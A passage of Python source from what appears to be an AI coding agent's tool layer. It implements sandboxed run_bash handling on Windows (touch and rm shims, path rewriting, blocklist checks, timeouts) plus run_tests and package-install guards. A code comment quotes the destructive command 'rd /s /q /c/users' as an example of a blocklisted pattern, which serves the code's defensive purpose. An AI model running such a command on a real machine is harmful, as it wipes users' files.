            if _touch_match and _HAS_SHELL_CHAIN:
                return ("[TOOL_ERROR: SHELL_CHAIN_UNSUPPORTED]\n"
                        "run_bash does not chain commands on Windows (found: "
                        "'&&', '||', ';', '|', '>', '<' or a subshell). The "
                        "shell shims would treat the operators as file names.\n"
                        "Run one command per call, or create the file with "
                        "write_file.")
            if _touch_match:
                _touch_raw = _touch_match.group(1).strip()
                _touch_flags, _touch_files = _parse_shim_tokens(
                    _split_shim_args(_touch_raw),
                    value_flags=("-t", "-d", "-r", "--date", "--reference"),
                )
                if not _touch_files:
                    return "[touch error]: no target path specified"
                _touch_no_create = any(
                    f == "--no-create"
                    or (f.startswith("-") and not f.startswith("--") and "c" in f[1:])
                    for f in _touch_flags
                )
                # AUDIT-FIX M1 (2026-08-25): collect per-file exceptions
                def _do_touch():
                    _touch_done, _touch_errs = [], []
                    for _tf in _touch_files:
                        try:
                            _tp = _WPath(_tf)
                            if not _tp.is_absolute():
                                _tp = workspace / _tp
                            # S-SEC (2026-08-23): workspace lock check like mkdir.
                            if (werr := _inline_check_workspace(_tp, _workspace_lock, "run_bash")) is not None:
                                return werr
                            if _touch_no_create and not _tp.exists():
                                continue
                            _tp.parent.mkdir(parents=True, exist_ok=True)
                            _tp.touch(exist_ok=True)
                            _touch_done.append(str(_tf))
                        except Exception as _te:
                            _touch_errs.append(f"{_tf}: {_te}")
                    if _touch_errs:
                        return "[touch error]: " + "; ".join(_touch_errs)
                    return f"[exit 0 - touched {len(_touch_done)} file(s)]"

                return await asyncio.to_thread(_do_touch)

            _rm_match = _re_win.match(r'rm\s+(.*)', cmd.strip(), _re_win.DOTALL)
            if _rm_match and cmd.strip().startswith("rm ") and _HAS_SHELL_CHAIN:
                return ("[TOOL_ERROR: SHELL_CHAIN_UNSUPPORTED]\n"
                        "run_bash does not chain commands on Windows (found a "
                        "shell operator). Run one command per call.")
            if _rm_match and cmd.strip().startswith("rm "):
                _rm_raw = _rm_match.group(1).strip()
                _rm_flags, _rm_targets = _parse_shim_tokens_quoted(_split_shim_args_quoted(_rm_raw))
                if not _rm_targets:
                    return "[rm error]: no target path specified"
                _rm_force = any(
                    f == "--force"
                    or (f.startswith("-") and not f.startswith("--") and "f" in f[1:].lower())
                    for f in _rm_flags
                )
                _rm_recursive = any(
                    f == "--recursive"
                    or (f.startswith("-") and not f.startswith("--") and "r" in f[1:].lower())
                    for f in _rm_flags
                )
                _rm_dir = any(
                    f == "--dir"
                    or (f.startswith("-") and not f.startswith("--") and "d" in f[1:].lower())
                    for f in _rm_flags
                )
                def _do_rm():
                    try:
                        _ws_res = Path(workspace).resolve()
                    except OSError:
                        _ws_res = Path(workspace)
                    _lock_res = None
                    if _workspace_lock is not None:
                        try:
                            _lock_res = Path(_workspace_lock).resolve()
                        except OSError:
                            _lock_res = Path(_workspace_lock)
                    _rm_done, _rm_errs = [], []
                    _concrete_targets: list[tuple[str, Path]] = []
                    for _rt, _was_quoted in _rm_targets:
                        if not _rt.strip():
                            _rm_errs.append(f"{_rt!r}: refusing empty path")
                            continue
                        if not _was_quoted and glob.has_magic(_rt):
                            _rt_path = _WPath(_rt)
                            if ".." in _rt_path.parts:
                                _rm_errs.append(f"{_rt}: refusing '..' in glob pattern (RUN_BASH_BLOCKED)")
                                continue
                            if _rt_path.is_absolute():
                                _base_p = _rt_path
                                while glob.has_magic(str(_base_p)) and _base_p.parent != _base_p:
                                    _base_p = _base_p.parent
                                _pat_p = _rt
                            else:
                                _non_magic_parts: list[str] = []
                                for _pt in _rt_path.parts:
                                    if glob.has_magic(_pt):
                                        break
                                    _non_magic_parts.append(_pt)
                                _base_p = workspace.joinpath(*_non_magic_parts) if _non_magic_parts else workspace
                                _magic_tail = _rt_path.parts[len(_non_magic_parts):]
                                _pat_p = str(_WPath(glob.escape(str(_base_p))).joinpath(*_magic_tail))
                            try:
                                _base_res = _base_p.resolve()
                            except OSError:
                                _base_res = _base_p
                            _checked_base = _inline_check_workspace(_base_res, _workspace_lock, "run_bash")
                            if _checked_base is not None:
                                _rm_errs.append(f"{_rt}: {_checked_base}")
                                continue
                            _matches = sorted(glob.glob(_pat_p, recursive="**" in _rt))
                            if not _matches:
                                if not _rm_force:
                                    _rm_errs.append(f"{_rt}: no matching files")
                                continue
                            for _m_str in _matches:
                                _mp = _WPath(_m_str)
                                try:
                                    _disp = str(_mp.resolve().relative_to(_ws_res))
                                except (ValueError, OSError):
                                    _disp = _m_str
                                _concrete_targets.append((_disp, _mp))
                        else:
                            _rp = _WPath(_rt)
                            if not _rp.is_absolute():
                                _rp = workspace / _rp
                            _concrete_targets.append((_rt, _rp))

                    def _rm_onexc(func, path, _exc):
                        try:
                            os.chmod(path, stat.S_IWRITE | stat.S_IREAD)
                        except OSError:
                            pass
                        func(path)

                    for _disp, _rp in _concrete_targets:
                        _is_junc = _is_junction(_rp)
                        if _is_junc:
                            try:
                                _junc_abs = Path(os.path.abspath(str(_rp)))
                            except OSError:
                                _junc_abs = _rp
                            if (
                                _junc_abs == _ws_res
                                or (_lock_res is not None and _junc_abs == _lock_res)
                                or _ws_res.is_relative_to(_junc_abs)
                                or (_lock_res is not None and _lock_res.is_relative_to(_junc_abs))
                            ):
                                _rm_errs.append(f"{_disp}: refusing to delete workspace root (RUN_BASH_BLOCKED)")
                                continue
                            if _is_protected_path(_junc_abs) or is_secret_path(_junc_abs, _ws_res):
                                _rm_errs.append(f"{_disp}: protected or secret path blocked (RUN_BASH_BLOCKED)")
                                continue
                            _checked_j = _inline_check_workspace(_rp.parent, _workspace_lock, "run_bash")
                            if _checked_j is not None:
                                _rm_errs.append(f"{_disp}: {_checked_j}")
                                continue
                            try:
                                os.rmdir(_rp)
                                _rm_done.append(_disp)
                            except OSError as _rme:
                                _rm_errs.append(f"{_disp}: {_rme}")
                            continue

                        _checked_pre = _inline_check_workspace(_rp, _workspace_lock, "run_bash")
                        if _checked_pre is not None:
                            _rm_errs.append(f"{_disp}: {_checked_pre}")
                            continue
                        try:
                            _rp_res = _rp.resolve()
                        except OSError:
                            _rp_res = _rp
                        # Guard against deleting the workspace root (e.g. `rm -r .` or resolved == root)
                        if (
                            _rp_res == _ws_res
                            or (_lock_res is not None and _rp_res == _lock_res)
                            or _ws_res.is_relative_to(_rp_res)
                            or (_lock_res is not None and _lock_res.is_relative_to(_rp_res))
                        ):
                            _rm_errs.append(f"{_disp}: refusing to delete workspace root (RUN_BASH_BLOCKED)")
                            continue
                        # Validate path is within workspace
                        _checked = _inline_check_workspace(_rp_res, _workspace_lock, "run_bash")
                        if _checked is not None:
                            _rm_errs.append(f"{_disp}: {_checked}")
                            continue
                        if not _rp.is_symlink() and not _rp_res.exists():
                            if not _rm_force:
                                _rm_errs.append(f"{_disp}: no such file or directory")
                            continue
                        try:
                            if _rp.is_symlink():
                                _rp.unlink()
                            elif _rp_res.is_dir():
                                if not (_rm_recursive or _rm_dir):
                                    _rm_errs.append(f"{_disp}: is a directory (use -r)")
                                    continue
                                if _rm_recursive:
                                    if _rm_force:
                                        shutil.rmtree(_rp_res, onexc=_rm_onexc)
                                    else:
                                        shutil.rmtree(_rp_res)
                                else:
                                    os.rmdir(_rp_res)
                            else:
                                _rp_res.unlink()
                            _rm_done.append(_disp)
                        except Exception as _rme:
                            _rm_errs.append(f"{_disp}: {_rme}")
                    if _rm_errs:
                        return "[rm error]: " + "; ".join(_rm_errs)
                    if not _rm_done:
                        return "[exit 0 - nothing to remove]"
                    return f"[exit 0 - removed: {', '.join(_rm_done)}]"

                return await asyncio.to_thread(_do_rm)

            # POSIX-DRIVE-FIX (2026-10-17, live): the model writes `/c/Users/...`
            # (what Git Bash shows on Windows). The old rewrite turned that into
            # `C:\\Users\\...` - BACKSLASHES inside a bash command. bash strips
            # them as escapes, so the path collapsed into garbage:
            #   python3 C:\\Users\\<user>\\Desktop\\x.py
            #     -> can't open file 'C:\\\\Users\\\\<user>\\\\Desktop\\\\x.py'
            #     (live: "bash exiting", exit 2 on every absolute path, and the
            #      model then looped on quoting/`C:` theories)
            # Forward slashes are accepted by bash itself AND by native Windows
            # binaries (python.exe/node.exe), so `C:/Users/...` is the only form
            # that works on both sides. Only genuine existing drive mounts are
            # rewritten so sed/grep/awk patterns (`/a/`, `/c/foo`) stay intact.
            _cmd_unix_fixed = re.sub(
                r'(?<![^\s=:\x27"])/([a-zA-Z])/(?=[A-Za-z0-9._~-]{2}|[A-Za-z0-9._~-]/[A-Za-z0-9._~-])',
                lambda _m: (_m.group(1).upper() + ":/") if _should_rewrite_posix_drive(cmd, _m) else _m.group(0),
                cmd)
            if _cmd_unix_fixed != cmd:
                cmd = _cmd_unix_fixed
                # BLOCKLIST-RECHECK (audit 2026-10-24): the rewrite itself can
                # COMPLETE a dangerous pattern — "/c/users" -> "C:/users" turns
                # `rd /s /q /c/users` into a blocklisted form. The old second
                # entry-check was removed as "redundant on unchanged cmd";
                # cmd IS reassigned above, so the rewritten string needs its
                # own check.
                _bl_rewrite = _bash_blocklisted(cmd)
                if _bl_rewrite is not None:
                    return _tool_error_response(
                        "RUN_BASH_BLOCKED",
                        f"Command blocked: dangerous pattern '{_bl_rewrite}' detected. Use safer alternatives.",
                        tool="run_bash" , details={"cmd": cmd[:400]})

            _cmd_translated = cmd
            _cd_strip = _re_win.match(
                r'cd\s+("([^"]+)"|([^&\s]+))\s+&&\s+(.*)', cmd.strip(), _re_win.DOTALL
            )
            if _cd_strip:
                _cd_target = _cd_strip.group(2) or _cd_strip.group(3)
                _cd_rest = _cd_strip.group(4).strip()
                from pathlib import Path as _PCD
                _pc = _PCD(_cd_target)
                if not _pc.is_absolute():
                    _pc = workspace / _pc
                try:
                    _cd_resolved = _pc.resolve()
                except OSError:
                    _cd_resolved = _pc
                try:
                    _ws_resolved = workspace.resolve()
                except OSError:
                    _ws_resolved = workspace
                if str(_cd_resolved).rstrip("\\/").lower() == str(_ws_resolved).rstrip("\\/").lower():
                    _cmd_translated = _cd_rest

            _and_parts = _split_unquoted_and(_cmd_translated)
            if len(_and_parts) > 1:
                _ps_seq = []
                for _ap in _and_parts[:-1]:
                    _ps_seq.append(_ap.strip())
                    _ps_seq.append(
                        "if (-not $? -or ($LASTEXITCODE -and $LASTEXITCODE -ne 0)) "
                        "{ exit $(if ($LASTEXITCODE) { $LASTEXITCODE } else { 1 }) }"
                    )
                _ps_seq.append(_and_parts[-1].strip())
                _cmd_translated = "; ".join(_ps_seq)

            if re.search(r"(?<![-\w])(curl|wget)(?=[\s.]|$)", _cmd_translated, re.IGNORECASE):
                _cmd_translated = (
                    "Remove-Item alias:curl,alias:wget -ErrorAction SilentlyContinue; "
                    + _cmd_translated
                )

            if _has_unquoted_token(_cmd_translated, "2>&1"):
                _cmd_translated = (
                    "$ErrorActionPreference='Continue'; $__ok=$true; "
                    + "& { " + _cmd_translated + " } 2>&1 | ForEach-Object { "
                    + "if ($_ -is [System.Management.Automation.ErrorRecord] "
                    + "-and $_.Exception -isnot [System.Management.Automation.RemoteException]) { $__ok=$false }; "
                    + "\"$_\" }; "
                    + "if ($LASTEXITCODE -and $LASTEXITCODE -ne 0) { exit $LASTEXITCODE } "
                    + "elseif (-not $__ok) { exit 1 } else { exit 0 }"
                )

        _cmd_l = cmd.lower()
        _is_local_curl = ("curl " in _cmd_l and any(lh in _cmd_l for lh in ("localhost", "127.0.0.1", "[::1]")))
        _is_long_cmd = (
            any(k in _cmd_l for k in (
                "mvn ", "gradle", "cmake ", "ninja ",
                "npm install", "npm ci", "npm run build",
                "pnpm install", "yarn install", "bun install", "poetry install",
                "cargo build", "cargo test", "dotnet build", "dotnet restore",
                "pip install", "go build", "go test", "docker build",
                "docker compose", "docker-compose",
                "pytest", "py.test", "python -m pytest", "python3 -m pytest", "unittest",
                "wget ", "invoke-webrequest", "iwr ", "start-bitstransfer",
                "rsync ", "git clone", "git fetch", "git pull", "git lfs",
                "hf download", "huggingface-cli", "docker pull",
                "uv sync", "uv pip", "uv python", "uv tool",
                "setup_models", "install.bat", "install_linux",
            ))
            or ("curl " in _cmd_l and not _is_local_curl)
            or bool(re.search(r"(?:^|[;&|]\s*)(?:g?make|nmake|mingw32-make)(?:\s|$)", _cmd_l))
            or bool(re.search(r"\b(?:fetch|download)[_-][a-z0-9_.-]+\.(?:py|sh|bat|ps1|mjs|js)\b", _cmd_l))
        )
        _build_timeout = 600
        try:
            from core.state import settings as _hs_settings
            _build_timeout = int(_hs_settings.get("duo_run_bash_build_timeout_s", 600))
        except (ImportError, AttributeError, TypeError, ValueError):
            _build_timeout = 600
        _build_timeout = max(90, min(3600, _build_timeout))
        _bash_timeout = _build_timeout if _is_long_cmd else 90
        _raw_to = args.get("timeout")
        if _raw_to is not None and not isinstance(_raw_to, bool):
            try:
                _explicit_to = int(float(_raw_to))
                if _explicit_to > 0:
                    _bash_timeout = max(10, min(3600, _explicit_to))
            except (TypeError, ValueError):
                pass

        async def _keep_alive():
            try:
                from backend.llama_server_manager import manager as _ka_mgr
                while True:
                    await asyncio.sleep(30)
                    for _sl in _ka_mgr._slots:
                        if _sl.model and _sl.is_running:
                            _sl.touch()
            except Exception:
                pass

        _ka_task = asyncio.create_task(_keep_alive()) if _bash_timeout > 90 else None
        try:
            _win_bash_exe = ""
            if sys.platform == "win32" and _run_bash_shell_mode() == "bash":
                _win_bash_exe = _windows_bash_path()
            if _win_bash_exe:
                # AUDIT FIX (1.3.3): the model's command runs in bash
                # verbatim - the powershell translation layer above is
                # skipped (POSIX syntax works natively there).
                # VENV-SHIMS (2026-11-19): uv venvs ship python.exe without
                # pip.exe or python3.exe; bare `pip`/`python3` fell through PATH
                # to global/broken Python installations.
                _bash_cmd = _rewrite_win_native_dev_null(
                    _rewrite_win_tmp_paths(_normalize_win_bash_venv_paths(cmd))
                )
                _stream_cmd = _build_win_shell_cmd(
                    with_test_status(_bash_cmd), mode="bash", win_bash=_win_bash_exe, orig_cmd=cmd
                )
            elif sys.platform == "win32":
                # OEM-Codepage (e.g. cp850) — bytes.decode() (UTF-8) corrupted non-ASCII
                _stream_cmd = _build_win_shell_cmd(
                    _cmd_translated, mode="powershell", orig_cmd=cmd
                )
            else:
                _stream_cmd = [_BASH_BIN, "-c", with_test_status(cmd) if "bash" in _BASH_BIN else cmd]  # X6: not every distro ships /bin/bash
            # BENCH-CONTAINER (2026-11-10): external benchmarks can bind-mount
            # the workspace into the task image. Commands must then run in that
            # image (real deps/test runner), while file tools keep editing the
            # host workspace. No mapping -> unchanged host execution.
            try:
                from tools.bench_container import bash_argv as _bench_bash_argv
                _bench_cmd = _bench_bash_argv(cmd, workspace)
            except (ImportError, OSError, ValueError):
                _bench_cmd = None
            if _bench_cmd:
                _stream_cmd = _bench_cmd
                _bash_timeout = max(_bash_timeout, 1800)
            elif _is_unscoped_pip_install(cmd, workspace):
                return _tool_error_response(
                    "PIP_NO_WORKSPACE_VENV",
                    "pip install refused: no .venv found in the workspace. Installing into "
                    "the global system Python or HiveMind server venv is not allowed. "
                    "Create a project venv first: 'python -m venv .venv' (or 'uv venv --seed'), "
                    "then re-run 'pip install ...' — run_bash will automatically use .venv.",
                    tool="run_bash",
                    details={"cmd": str(cmd)[:400]},
                )
            _exec_cwd = workspace
            if not _exec_cwd.is_dir():
                if _workspace_lock is not None:
                    return _tool_error_response(
                        "RUN_BASH_CWD_MISSING",
                        f"Workspace directory no longer exists: {workspace}. "
                        "Recreate it or switch workspace before running shell commands.",
                        tool="run_bash",
                        details={"cmd": str(cmd)[:400]},
                    )
                import tempfile as _tf
                _cand = _exec_cwd.parent
                while not _cand.is_dir() and _cand.parent != _cand:
                    _cand = _cand.parent
                _exec_cwd = _cand if _cand.is_dir() else Path(_tf.gettempdir())
            from tools.background import background_part
            _bg_cmd = None if _bench_cmd else background_part(cmd)
            if _bg_cmd:
                # start_background uses PowerShell only in powershell mode (bash
                # mode without Git Bash falls back to cmd.exe, which knows &&)
                if sys.platform == "win32" and _run_bash_shell_mode() == "powershell":
                    _bg_cmd = background_part(_cmd_translated) or _cmd_translated  # without the trailing &
                _bg_res = await _start_in_background(_bg_cmd, _exec_cwd)
                if isinstance(_bg_res, str):
                    return _bg_res
                # It ended right away: an ordinary command with an ordinary result.
                (stdout_raw, returncode), stderr_raw, timed_out = _bg_res, "", False
            else:
                stdout_raw, stderr_raw, returncode, timed_out = await _stream_proc(
                    _stream_cmd, _bash_timeout, str(_exec_cwd),
                    _tool_env_with_python(workspace),
                )
        finally:
            if _ka_task:
                _ka_task.cancel()

        if timed_out:
            # S-SEC (2026-08-23): tree kill now happens IN _stream_proc per
            # the result actively coaches there; server/watcher patterns
            _partial_out, _partial_err, _partial_block = _format_timeout_partial(
                stdout_raw, stderr_raw
            )
            _hint = (
                "\n\nIf this is a long-running process (dev server, watcher, or interactive GUI/game main loop), "
                "do NOT re-run it directly in run_bash — use start_background for servers, or verify "
                "GUI/game modules with a non-blocking smoke test / headless script instead. "
                "For slow finite scripts (downloads, builds, data processing), pass timeout (up to 3600s)."
            )
            return _tool_error_response(
                "RUN_BASH_TIMEOUT",
                f"run_bash timed out after {_bash_timeout}s. Consider splitting the command."
                + _partial_block
                + _hint,
                tool="run_bash",
                details={
                    "cmd": str(cmd)[:400],
                    "timeout_s": int(_bash_timeout),
                })

        stdout = stdout_raw.strip("\r\n")
        stderr = stderr_raw.strip()
        # SHELL-NAME (2026-10-15): computed unconditionally - the NONZERO
        # error must name the shell that ran so a PS-syntax-into-bash
        # mismatch is diagnosable even when stdout is non-empty.
        _shell_name = ("bash (Git Bash)" if _win_bash_exe
                       else "powershell.exe (Windows)" if sys.platform == "win32"
                       else "bash")
        if with_test_status(cmd) == cmd and _is_search_no_match(cmd, returncode, stdout, stderr):
            return "[run_bash: exit 1 — no matches found]"
        result = ""
        if _exec_cwd != workspace:
            result += f"[note: workspace '{workspace}' did not exist; ran in '{_exec_cwd}']\n"
        if stderr:
            result += f"[stderr]\n{stderr}\n---\n"
        result += stdout
        if returncode != 0:
            result += f"\n[exit code: {returncode}]"
        if returncode != 0 and not stdout.strip():
            result += f"\n[shell: {_shell_name}]"
        _shell_note = ""
        if returncode != 0 and _win_bash_exe \
                and "command not found" in (stderr or "").lower() \
                and re.search(r"(Test-Path|Get-ChildItem|Get-Content|Remove-Item|"
                              r"\$LASTEXITCODE|\$env:)", cmd):
            # the model emitted POWERSHELL syntax into the bash shell -
            # coach it instead of letting it loop on the same error
            _shell_note = ("\n[shell note: the shell is bash (Git Bash). Use POSIX syntax "
                           "- ls, cat, rm, cp, test -d; PowerShell cmdlets like "
                           "Get-ChildItem/Test-Path do not exist here.]")
            result += _shell_note

        _is_docker_detached = (
            returncode == 0 and not result.strip()
            and ("docker compose" in _cmd_l or "docker-compose" in _cmd_l)
            and " -d" in _cmd_l
        )
        if _is_docker_detached:
            result = (
                "[exit 0 - docker compose started detached. Containers running in background.]\n"
                "Check status: docker compose ps\n"
                "Check logs:   docker compose logs --tail=50"
            )

        if len(result) > 16000:
            _head = 4000
            _tail = 12000
            _dropped = len(result) - (_head + _tail)
            result = (
                result[:_head]
                + f"\n\n[OUTPUT TRUNCATED: hard cap 16000 chars — dropped {_dropped} middle chars]\n\n"
                + result[-_tail:]
            )

        if returncode != 0:
            if not result:
                _result_tail = "(no output)"
            elif len(result) <= 3400:
                _result_tail = result
            elif stderr and stdout.strip():
                _err_part = _tail_slice(stderr, 1400)
                _out_budget = max(600, 3400 - len(_err_part) - 60 - len(_shell_note))
                _out_part = _tail_slice(stdout, _out_budget)
                _result_tail = (
                    f"[stderr]\n{_err_part}\n---\n{_out_part}"
                    f"\n[exit code: {returncode}]{_shell_note}"
                )
            else:
                _result_tail = _tail_slice(result, 3400)
            _err = _tool_error_response(
                "RUN_BASH_NONZERO",
                f"run_bash exited with code {returncode} (shell: {_shell_name}).\n{_result_tail}",
                tool="run_bash" ,
                details={
                    "cmd": str(cmd)[:400],
                    "exit_code": int(returncode),
                })
            # PIP-HINT-IN-RUN_BASH (2026-10-17): the same "no wheel for this
            # Python" guidance must reach the model when IT runs pip itself.
            # install_package is tier 99 and is dropped at small windows, so at
            # exactly the sizes where a small model needs the hint, run_bash is
            # the only remaining path.
            _pkgs = _pip_packages_from_cmd(str(cmd))
            if _pkgs and any(_p in _err for _p in _PIP_SOURCE_BUILD_MARKERS):
                _err += _pip_source_build_hint(_pkgs)
            return _err
        _out_ok = f"[run_bash: exit 0]\n{result}" if result else "[run_bash: exit 0 — no output]"
        _pkgs_ok = _pip_packages_from_cmd(str(cmd))
        _low_ok = result.lower()
        if (
            _pkgs_ok
            and "|" in str(cmd)
            and "successfully installed" not in _low_ok
            and any(_p in result for _p in _PIP_SOURCE_BUILD_MARKERS)
            and any(_em in _low_ok for _em in ("error", "exit code:", "failed", "did not run successfully", "traceback"))
        ):
            _out_ok += _pip_source_build_hint(_pkgs_ok)
        return _out_ok
    except Exception as e:
        return _tool_error_response(
            "RUN_BASH_EXEC_ERROR",
            f"run_bash execution error: {e}",
            tool="run_bash" ,
            details={"cmd": str(cmd)[:400]})


# ── Deterministic error rollup (core/error_rollup.py) ────────────────────────

def _error_rollup_enabled() -> bool:
    try:
        from core import state as _er_st
        return bool(_er_st.settings.get("duo_error_rollup", True))
    except (ImportError, AttributeError, TypeError, ValueError):
        return True


def _error_rollup_state():
    """Return (run_id, RollupState) or (None, None) when no active run context."""
    try:
        from tools.runner import _current_run_id as _crid_rollup
    except (ImportError, AttributeError):
        return None, None
    run_id = _crid_rollup.get() or ""
    if not run_id:
        return None, None
    try:
        from core.error_rollup import get_run_state
        return run_id, get_run_state(run_id)
    except Exception:
        return None, None


def _rollup_test_failure(tr, original: str) -> str:
    """Compact repeated failures (PERSISTS/FIXED/REOPENED). First failing round
    stays untouched; the rollup only kicks in once a signature repeats."""
    if not _error_rollup_enabled():
        return original
    _run_id, _st = _error_rollup_state()
    if _st is None:
        return original
    try:
        from core.error_rollup import parse_errors, render_rollup
        from hive_functions.test_runner import failure_headline
        _items = parse_errors(getattr(tr, "raw_output", None) or "")
    except Exception:
        return original
    if not _items:
        return original
    try:
        _res = _st.ingest(_items)
    except Exception:
        return original
    if not _res.get("changed"):
        return original
    try:
        _lines = render_rollup(_res)
        _head = (
            f"[TEST-RESULT] ❌ {failure_headline(getattr(tr, 'failure_count', 0))} "
            f"({getattr(tr, 'language', '?')})\nCommand: {getattr(tr, 'command', '')}"
        )
        return _head + "\n\nErrors:\n" + "\n".join(_lines) + \
            "\n\nFix the above failures. Run tests again after fixing."
    except Exception:
        return original


def _rollup_note_clean() -> None:
    """A green run marks all still-active signatures as resolved (so an identical
    later failure renders as REOPENED, not NEW)."""
    if not _error_rollup_enabled():
        return
    _run_id, _st = _error_rollup_state()
    if _st is None:
        return
    try:
        _st.mark_all_fixed()
    except (AttributeError, KeyError, TypeError, ValueError, RuntimeError):
        pass


async def _inline_tool_run_tests(args: dict, _workspace: Path, workspace_lock: str | None) -> str:

    # BENCH-CONTAINER: run_tests uses the host test runner, which is the wrong
    # environment for a task-container benchmark. Make the limitation explicit
    # instead of feeding the coder host-side import errors.
    try:
        from tools.bench_container import container_info as _bench_container_info
        if _bench_container_info(_workspace) is not None:
            return _tool_error_response(
                "RUN_TESTS_UNAVAILABLE",
                "run_tests is unavailable in a benchmark container workspace. "
                "Use run_bash with the repository's test command.",
                tool="run_tests")
    except (ImportError, OSError, ValueError):
        pass

    if _shared._run_test_suite is None:
        return _tool_error_response(
            "RUN_TESTS_UNAVAILABLE",
            "run_tests is unavailable (test runner not wired). Use run_bash with the test command instead.",
            tool="run_tests" )
    _ws_str = str(workspace_lock or _workspace or os.environ.get("HIVEMIND_WORKSPACE", "."))
    # STATIC-ONLY (2026-11-04): a run that only wrote static assets has no
    # testable code. Running the workspace suite here surfaced unrelated
    # pre-existing failures and sent small models into an edit/test loop.
    _needs_tests_rt = None
    _rt_written = []
    try:
        from core.duo.preflight import (
            needs_test_verification as _needs_tests_rt)
        from tools.runner import _files_written_in_run as _fw_ctx_rt
        _rt_written = [str(_p) for _p in (_fw_ctx_rt.get(None) or ())]
    except (ImportError, AttributeError, TypeError):
        _needs_tests_rt = None
    if not _rt_written:
        try:
            from tools.runner import (
                _current_run_id as _rt_rid_ctx,
                _files_written_by_run as _rt_registry)
            _rt_rid = str(_rt_rid_ctx.get(None) or "")
            if _rt_rid:
                _rt_written = [str(_p) for _p in
                               _rt_registry.get(_rt_rid, set())]
        except (ImportError, AttributeError, TypeError):
            pass
    if (_needs_tests_rt is not None and _rt_written
            and not _needs_tests_rt(_rt_written)):
        return ("[TEST-RESULT] ⏭ No testable code changed (static assets only) "
                "- test run skipped. Do not call run_tests again in this run.")
    try:
        _timeout = int(args.get("timeout") or 90)
    except (TypeError, ValueError):
        _timeout = 90
    _timeout = max(10, min(300, _timeout))
    _lang = str(args.get("lang_override") or "").strip() or None
    # SELECTIVE-TESTS (D4, 2026-11-09): run only the tests mapped to the
    # files this run wrote. An explicit target list wins; otherwise the
    # testmap maps written source/test paths and the full suite stays the
    # fallback when nothing maps. Opt out with duo_selective_tests=false.
    _scoped_paths: list[str] = []
    _ws_root = Path(_ws_str).resolve()
    try:
        _raw_targets = args.get("paths") or args.get("targets")
        if isinstance(_raw_targets, str):
            _raw_targets = [p for p in re.split(r"[,\s]+", _raw_targets) if p]
        if isinstance(_raw_targets, list) and _raw_targets:
            for _raw_p in _raw_targets[:40]:
                _p_str = str(_raw_p or "").strip()
                if not _p_str:
                    continue
                if _p_str.startswith("-"):
                    return _tool_error_response(
                        "INVALID_ARGUMENT",
                        f"Test target '{_p_str}' must not start with '-'.",
                        tool="run_tests",
                        details={"path": _p_str},
                    )
                _file_part, _sep, _node_id = _p_str.partition("::")
                if not _file_part:
                    return _tool_error_response(
                        "INVALID_ARGUMENT",
                        f"Test target '{_p_str}' has no file path before '::'.",
                        tool="run_tests",
                        details={"path": _p_str},
                    )
                try:
                    _cand = (_ws_root / _file_part).resolve()
                    _rel = _cand.relative_to(_ws_root).as_posix()
                except ValueError:
                    return _tool_error_response(
                        "PATH_OUTSIDE_WORKSPACE",
                        f"Test target '{_p_str}' resolves outside workspace '{_ws_root}'.",
                        tool="run_tests",
                        details={"path": _p_str, "workspace": str(_ws_root)},
                    )
                except (OSError, RuntimeError) as _tpe:
                    return _tool_error_response(
                        "INVALID_ARGUMENT",
                        f"Invalid test target '{_p_str}': {_tpe}",
                        tool="run_tests",
                        details={"path": _p_str},
                    )
                if _rel.startswith("-"):
                    return _tool_error_response(
                        "INVALID_ARGUMENT",
                        f"Test target '{_p_str}' must not start with '-'.",
                        tool="run_tests",
                        details={"path": _p_str},
                    )
                _scoped_paths.append((_rel or ".") + (_sep + _node_id if _sep else ""))
        else:
            try:
                from core.state import settings as _hs_settings
                _selective = bool(_hs_settings.get("duo_selective_tests", True))
            except (ImportError, AttributeError, TypeError):
                _selective = True
            if _selective and _rt_written:
                try:
                    from hive_functions.testmap import map_edits_to_tests
                    _scoped_paths = map_edits_to_tests(_ws_str, _rt_written)
                except (ImportError, OSError, ValueError, TypeError):
                    _scoped_paths = []
    except (AttributeError, TypeError, ValueError):
        _scoped_paths = []
    _chat_id = ""
    try:
        from tools.runner import _current_run_id as _crid_run_tests
        _chat_id = _crid_run_tests.get() or ""
    except (ImportError, AttributeError, LookupError):
        pass
    try:
        _tr = await _shared._run_test_suite(
            workspace=str(Path(_ws_str).resolve()),
            timeout=_timeout,
            lang_override=_lang,
            chat_id=_chat_id,
            paths=(_scoped_paths or None),
        )
    except Exception as e:
        return _tool_error_response(
            "RUN_TESTS_EXEC_ERROR",
            f"run_tests crashed: {type(e).__name__}: {str(e)[:200]}",
            tool="run_tests" )
    if _tr.is_clean():
        _rollup_note_clean()
        return f"[TEST-RESULT] ✅ All tests passed ({_tr.language}). Command: {_tr.command}"
    if _tr.no_tests_ran():
        _tail = (_tr.raw_output or "").strip()[-400:]
        if not _tail and _tr.inject_msg:
            _tail = _tr.inject_msg[:400]
        return (
            f"[TEST-RESULT] ⚠️ No tests found or no test command available "
            f"({_tr.language}). Command: {_tr.command}"
            + (f"\n{_tail}" if _tail else "")
        )
    return _rollup_test_failure(_tr, _tr.inject_msg or "[TEST-RESULT] No result from test runner.")


async def _inline_tool_install_package(args: dict, workspace: Path, workspace_lock: str | None) -> str:
    manager = str(args.get("manager", "")).strip().lower()
    packages = str(args.get("packages", "")).strip()
    dev = bool(args.get("dev", False))
    if not manager or not packages:
        return _tool_error_response(
            "INVALID_ARGUMENT",
            "install_package requires 'manager' (npm/pip/cargo/go/dotnet/composer) "
            "and 'packages' (space-separated list).",
            tool="install_package" )
    if manager not in _INSTALL_CMDS:
        return _tool_error_response(
            "INVALID_ARGUMENT",
            f"Unsupported manager '{manager}'. Supported: {', '.join(sorted(_INSTALL_CMDS))}.",
            tool="install_package" )
    ok_pkgs, pkgs_msg = _validate_install_packages(packages)
    if not ok_pkgs:
        return _tool_error_response("INVALID_ARGUMENT", f"packages rejected: {pkgs_msg}", tool="install_package")
    packages = pkgs_msg
    # PLAYWRIGHT-PREINSTALLED (2026-11-05, live): the engine's browser tool
    # already ships Playwright + Chromium (installed by install.bat). Models
    # kept burning whole rounds on "pip install playwright" / "playwright
    # install chromium" (the latter also blows the run_bash timeout). Point
    # at the browser tool instead of running a doomed install.
    if "playwright" in packages.lower():
        return _tool_error_response(
            "INSTALL_PLAYWRIGHT_UNNECESSARY",
            "Playwright is already installed for this engine - the browser "
            "tool uses it directly (Chromium included). Do NOT install "
            "playwright or run 'playwright install'. To open or verify a "
            "local page, call the browser tool with action 'navigate'.",
            tool="install_package")
    # PIP-VENV-GUARD (2026-09-13): "python -m pip" resolves via the inherited
    # PATH — without a workspace venv it installs into HIVEMIND'S OWN venv and
